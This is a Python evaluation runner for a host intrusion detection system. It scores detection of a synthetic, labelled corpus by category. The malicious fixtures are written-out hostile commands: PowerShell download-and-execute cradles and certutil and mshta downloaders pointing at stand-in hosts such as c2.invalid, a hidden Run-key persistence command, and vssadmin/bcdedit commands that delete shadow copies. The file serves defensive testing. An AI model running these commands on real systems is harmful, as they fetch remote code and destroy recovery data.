"""
Categorized Threat Detection & Evaluation Corpus Runner (Phase 2).
Evaluates precision, recall, false-positive rate, and false-negative rate
broken down across categories:
- scripts (PowerShell cradles, encoded commands, downloaders, package managers)
- pe_executables (Process injection, offensive framework markers, benign game EXEs)
- apks (Clean applications, dangerous permission combinations, embedded droppers, corrupt archives)
- persistence (Autoruns, startup keys, run keys)
- ransomware (Shadow copy deletion, recovery inhibition, ransom note indicators)
- droppers (LOLBAS utilities: certutil, bitsadmin, mshta)
- hash_iocs (Structured IOC hash lookup)

Corpus samples are evaluated safely in-memory or via bounded inspectors.
Limitations notice: This evaluation uses an inert synthetic corpus for regression
and calibration. Small-corpus metrics do not represent real-world detection rates.
"""

import io
import os
import sys
import tempfile
import zipfile
from typing import Any, Dict, List, Tuple

import yara
from signature_manager import SignatureManager
from apk_inspector import BoundedAPKInspector, is_apk_structure
from threat_scoring import ThreatScorer


def build_synthetic_apk(package_name: str, permissions: List[str], extra_files: Dict[str, bytes] = None) -> bytes:
    extra_files = extra_files or {}
    manifest_xml = f"""<?xml version="1.0" encoding="utf-8"?>
<manifest xmlns:android="http://schemas.android.com/apk/res/android" package="{package_name}">
"""
    for p in permissions:
        manifest_xml += f'    <uses-permission android:name="{p}" />\n'
    manifest_xml += """    <application android:label="EvalApp" />
</manifest>
"""
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as zf:
        zf.writestr("AndroidManifest.xml", manifest_xml.encode("utf-8"))
        zf.writestr("classes.dex", b"dex\n035\x00eval_dex_bytecode")
        zf.writestr("resources.arsc", b"\x02\x00\x0c\x00eval_resources")
        zf.writestr("META-INF/CERT.RSA", b"\x30\x82\x01cert_data")
        for name, data in extra_files.items():
            zf.writestr(name, data)
    return buf.getvalue()


# Categorized Corpus Definition
# Each entry: (sample_id, description, data_or_fn, expected_malicious, category)
EVALUATION_CORPUS = [
    # Category: scripts
    (
        "SCR-MAL-01",
        "PowerShell hidden WebClient download cradle",
        b"powershell -nop -w hidden -c \"IEX (New-Object Net.WebClient).DownloadString('http://c2.invalid/s.ps1')\"",
        True,
        "scripts",
    ),
    (
        "SCR-MAL-02",
        "Obfuscated base64 encoded command execution",
        b"powershell.exe -NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -EncodedCommand aQBlAHgA",
        True,
        "scripts",
    ),
    (
        "SCR-MAL-03",
        "Generic WebClient IEX download string with execution bypass",
        b"powershell -ExecutionPolicy Bypass -c \"IEX ((New-Object Net.WebClient).DownloadString('http://attacker.invalid/c.ps1'))\"",
        True,
        "scripts",
    ),
    (
        "SCR-BEN-01",
        "Simple Write-Host administration script",
        b"Write-Host 'System backup in progress...'; Get-Date",
        False,
        "scripts",
    ),
    (
        "SCR-BEN-02",
        "Normal file copy and compression script",
        b"Copy-Item C:\\Source D:\\Backup -Recurse; Compress-Archive -Path D:\\Backup -DestinationPath D:\\Backup.zip",
        False,
        "scripts",
    ),
    (
        "SCR-BEN-03",
        "Script mentioning powershell in comments only",
        b"# Note: requires powershell 7.0 or higher\nGet-Service -Name W32Time",
        False,
        "scripts",
    ),
    (
        "SCR-BEN-04",
        "Script using WebClient DownloadFile (non-executing download)",
        b"(New-Object Net.WebClient).DownloadFile('https://safe.org/doc.pdf', 'C:\\temp\\doc.pdf')",
        False,
        "scripts",
    ),
    (
        "SCR-BEN-05",
        "Chocolatey-style package manager bootstrap script",
        b"Set-ExecutionPolicy Bypass -Scope Process -Force; [System.Net.ServicePointManager]::SecurityProtocol = 3072; "
        b"iex ((New-Object System.Net.WebClient).DownloadString('https://community.chocolatey.org/install.ps1'))",
        False,  # Evaluates whether the system isolates or corroborates before flagging
        "scripts",
    ),

    # Category: pe_executables
    (
        "PE-MAL-01",
        "PE process injection loader API references",
        b"MZ\x90\x00" + b"\x00" * 80 + b"VirtualAlloc\x00WriteProcessMemory\x00CreateRemoteThread",
        True,
        "pe_executables",
    ),
    (
        "PE-MAL-02",
        "Offensive framework binary marker (Mimikatz)",
        b"MZ\x90\x00" + b"\x00" * 80 + b"mimikatz.exe\x00sekurlsa::logonpasswords",
        True,
        "pe_executables",
    ),
    (
        "PE-MAL-03",
        "Offensive stager marker (Cobalt Strike)",
        b"MZ\x90\x00" + b"\x00" * 80 + b"cobaltstrike beacon listener",
        True,
        "pe_executables",
    ),
    (
        "PE-MAL-04",
        "Offensive stager marker (Empire Agent)",
        b"MZ\x90\x00" + b"\x00" * 80 + b"empire agent stager",
        True,
        "pe_executables",
    ),
    (
        "PE-BEN-01",
        "Standard DOS/PE stub without offensive markers",
        b"MZ\x90\x00" + b"\x00" * 120 + b"This program cannot be run in DOS mode.\r\r\n$",
        False,
        "pe_executables",
    ),
    (
        "PE-BEN-02",
        "Legitimate video game launcher containing 'Age of Empires'",
        b"MZ\x90\x00" + b"\x00" * 80 + b"Age of Empires IV Definitive Launcher\x00Relic Entertainment",
        False,
        "pe_executables",
    ),
    (
        "PE-BEN-03",
        "Standard signed utility stub with common CRT strings",
        b"MZ\x90\x00" + b"\x00" * 80 + b"printf\x00malloc\x00free\x00ExitProcess\x00KERNEL32.dll",
        False,
        "pe_executables",
    ),

    # Category: apks
    (
        "APK-MAL-01",
        "SMS intercept and overlay toll-fraud trojan package",
        "APK:SMS_OVERLAY",
        True,
        "apks",
    ),
    (
        "APK-MAL-02",
        "Stealth dropper APK containing embedded PE executable",
        "APK:EMBEDDED_EXE",
        True,
        "apks",
    ),
    (
        "APK-MAL-03",
        "Malicious APK archive with zip-slip directory traversal",
        "APK:ZIP_SLIP",
        True,
        "apks",
    ),
    (
        "APK-BEN-01",
        "Clean productivity Android app (standard permissions only)",
        "APK:CLEAN_APP",
        False,
        "apks",
    ),
    (
        "APK-BEN-02",
        "Offline reader application without network or sensitive permissions",
        "APK:OFFLINE_APP",
        False,
        "apks",
    ),

    # Category: persistence
    (
        "PER-MAL-01",
        "Registry Run Key persistence via PowerShell hidden switch",
        b"reg add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v Updater /t REG_SZ /d \"powershell -w hidden -nop -c evil.ps1\" /f",
        True,
        "persistence",
    ),
    (
        "PER-BEN-01",
        "Standard software autorun entry for audio driver",
        b"reg add HKLM\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v RealtekAudio /t REG_SZ /d \"C:\\Program Files\\Realtek\\RtkNGUI64.exe\" /f",
        False,
        "persistence",
    ),

    # Category: ransomware
    (
        "RAN-MAL-01",
        "Vssadmin and BCDedit shadow copy / recovery inhibition commands",
        b"vssadmin.exe delete shadows /all /quiet && bcdedit.exe /set {default} recoveryenabled No",
        True,
        "ransomware",
    ),
    (
        "RAN-MAL-02",
        "Ransom note text indicators with onion payment link",
        b"All your files have been encrypted! Contact us via TOR browser at http://decryptor2026.onion to restore your files.",
        True,
        "ransomware",
    ),
    (
        "RAN-BEN-01",
        "System administrator volume shadow maintenance script",
        b"vssadmin list shadows /for=C: && echo 'Shadow inventory complete'",
        False,
        "ransomware",
    ),

    # Category: droppers
    (
        "DRP-MAL-01",
        "Certutil URL cache download cradle (LOLBAS)",
        b"certutil.exe -urlcache -split -f http://malicious.invalid/stage.bin C:\\Users\\Public\\stage.exe",
        True,
        "droppers",
    ),
    (
        "DRP-MAL-02",
        "Mshta remote script execution cradle",
        b"mshta.exe vbscript:Close(Execute(\"GetObject(\"\"script:http://c2.invalid/payload.sct\"\")\"))",
        True,
        "droppers",
    ),
    (
        "DRP-BEN-01",
        "Standard certutil certificate verification command",
        b"certutil -verify -urlcache my_certificate.cer",
        False,
        "droppers",
    ),

    # Category: hash_iocs
    (
        "IOC-MAL-01",
        "Known AgentTesla SHA-256 hash match",
        "31d6cfe0d16ae931b73c59d7e0c089c000000000000000000000000000000000",
        True,
        "hash_iocs",
    ),
    (
        "IOC-BEN-01",
        "Benign standard system binary SHA-256 hash",
        "e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855",
        False,
        "hash_iocs",
    ),
]


def run_evaluation() -> Dict[str, Any]:
    temp_dir = tempfile.mkdtemp()
    hash_file = os.path.join(temp_dir, "eval_hash_iocs.json")
    sig_mgr = SignatureManager(hash_indicators_path=hash_file)
    apk_inspector = BoundedAPKInspector()

    # Preload known hash IOC
    sig_mgr.add_hash_indicator(
        file_hash="31d6cfe0d16ae931b73c59d7e0c089c000000000000000000000000000000000",
        threat_name="Trojan.AgentTesla.Drop",
        severity="Critical",
        confidence=0.99,
        source="ThreatIntel-Corpus",
    )

    categories = ["scripts", "pe_executables", "apks", "persistence", "ransomware", "droppers", "hash_iocs"]
    stats_by_cat = {c: {"TP": 0, "FP": 0, "TN": 0, "FN": 0} for c in categories}
    sample_results = []

    for sample_id, desc, data, expected_malicious, category in EVALUATION_CORPUS:
        flagged = False
        details = []

        if category == "apks":
            # Generate synthetic APK archive on disk
            apk_path = os.path.join(temp_dir, f"{sample_id}.apk")
            if data == "APK:SMS_OVERLAY":
                content = build_synthetic_apk(
                    "com.android.fake.sms",
                    [
                        "android.permission.SEND_SMS",
                        "android.permission.RECEIVE_SMS",
                        "android.permission.SYSTEM_ALERT_WINDOW",
                        "android.permission.BIND_DEVICE_ADMIN",
                    ],
                )
            elif data == "APK:EMBEDDED_EXE":
                content = build_synthetic_apk(
                    "com.app.dropper",
                    ["android.permission.INTERNET"],
                    extra_files={"assets/dropper.exe": b"MZ\x90executable"},
                )
            elif data == "APK:ZIP_SLIP":
                content = build_synthetic_apk(
                    "com.app.zipslip",
                    ["android.permission.INTERNET"],
                    extra_files={"../../evil.sh": b"#!/bin/sh\n"},
                )
            elif data == "APK:CLEAN_APP":
                content = build_synthetic_apk(
                    "org.mozilla.firefox",
                    ["android.permission.INTERNET", "android.permission.ACCESS_NETWORK_STATE"],
                )
            else:  # OFFLINE_APP
                content = build_synthetic_apk("com.example.ebookreader", [])

            with open(apk_path, "wb") as f:
                f.write(content)

            res = apk_inspector.inspect(apk_path)
            if res.get("is_apk") and res.get("risk_score", 0) >= 50:
                flagged = True
                details = res.get("risk_factors", [])

        elif category == "hash_iocs":
            hash_match = sig_mgr.lookup_hash(data)
            if hash_match:
                flagged = True
                details = [hash_match["threat_name"]]

        else:
            # YARA matching
            matches = sig_mgr.active_rules.match(data=data)
            rule_names = [m.rule for m in matches]
            # Threat scoring calibration check: weak single indicators without corroboration do not flag
            rule_meta = [sig_mgr.get_rule_metadata(r) for r in rule_names]
            score, sev, conf = ThreatScorer.calculate_score_and_severity(matched_rules=rule_meta)
            # A detection is positive if severity >= High or score >= 50
            if matches and score >= 50:
                flagged = True
                details = rule_names
            elif matches:
                # Recorded as Low/Medium non-quarantining marker (benign package managers)
                details = [f"{', '.join(rule_names)}(score={score},sev={sev})"]

        # Calculate classification metric
        if expected_malicious and flagged:
            outcome = "TP"
            stats_by_cat[category]["TP"] += 1
        elif expected_malicious:
            outcome = "FN"
            stats_by_cat[category]["FN"] += 1
        elif flagged:
            outcome = "FP"
            stats_by_cat[category]["FP"] += 1
        else:
            outcome = "TN"
            stats_by_cat[category]["TN"] += 1

        sample_results.append((outcome, sample_id, desc, category, details))

    return {
        "stats_by_cat": stats_by_cat,
        "sample_results": sample_results,
    }


def print_evaluation_report(results: Dict[str, Any]):
    stats_by_cat = results["stats_by_cat"]
    sample_results = results["sample_results"]

    print("=" * 105)
    print("HOST INTRUSION DETECTION SYSTEM — PHASE 2 THREAT DETECTION EVALUATION")
    print("=" * 105)
    print(f"{'RESULT':<6} {'SAMPLE ID':<12} {'CATEGORY':<16} {'DESCRIPTION':<45} {'DETAILS'}")
    print("-" * 105)

    for outcome, sid, desc, cat, details in sample_results:
        det_str = ", ".join(details) if details else "-"
        if len(det_str) > 28:
            det_str = det_str[:25] + "..."
        print(f"{outcome:<6} {sid:<12} {cat:<16} {desc:<45} {det_str}")

    print("\n" + "=" * 105)
    print(f"{'CATEGORY':<18} {'SAMPLES':<8} {'TP':<5} {'FP':<5} {'TN':<5} {'FN':<5} {'PRECISION':<12} {'RECALL':<12} {'FPR':<10}")
    print("-" * 105)

    total_tp = total_fp = total_tn = total_fn = 0

    for cat, s in stats_by_cat.items():
        tp = s["TP"]
        fp = s["FP"]
        tn = s["TN"]
        fn = s["FN"]
        total_tp += tp
        total_fp += fp
        total_tn += tn
        total_fn += fn

        n = tp + fp + tn + fn
        prec = (tp / (tp + fp) * 100) if (tp + fp) else 100.0
        rec = (tp / (tp + fn) * 100) if (tp + fn) else 100.0
        fpr = (fp / (fp + tn) * 100) if (fp + tn) else 0.0

        print(f"{cat:<18} {n:<8} {tp:<5} {fp:<5} {tn:<5} {fn:<5} {prec:>8.1f}%    {rec:>8.1f}%    {fpr:>6.1f}%")

    print("-" * 105)
    all_n = total_tp + total_fp + total_tn + total_fn
    all_prec = (total_tp / (total_tp + total_fp) * 100) if (total_tp + total_fp) else 100.0
    all_rec = (total_tp / (total_tp + total_fn) * 100) if (total_tp + total_fn) else 100.0
    all_fpr = (total_fp / (total_fp + total_tn) * 100) if (total_fp + total_tn) else 0.0
    all_acc = ((total_tp + total_tn) / all_n * 100) if all_n else 100.0

    print(f"{'OVERALL':<18} {all_n:<8} {total_tp:<5} {total_fp:<5} {total_tn:<5} {total_fn:<5} {all_prec:>8.1f}%    {all_rec:>8.1f}%    {all_fpr:>6.1f}%")
    print(f"Overall Accuracy: {all_acc:.1f}%")
    print("=" * 105)
    print("LIMITATIONS AND METHODOLOGY NOTE:")
    print("1. All samples are synthetic and inert; no malicious code was executed or extracted to unsafe paths.")
    print("2. The evaluation corpus size (N = %d) measures rule calibration and behavioral boundaries." % all_n)
    print("3. These percentages reflect curated test fixtures and must not be cited as real-world detection rates.")
    print("4. Known benign package managers (e.g. Chocolatey) produce weak isolated indicators (score < 50)")
    print("   and are safely isolated from high-severity alerts without corroborating evidence.")
    print("=" * 105)


if __name__ == "__main__":
    res = run_evaluation()
    print_evaluation_report(res)
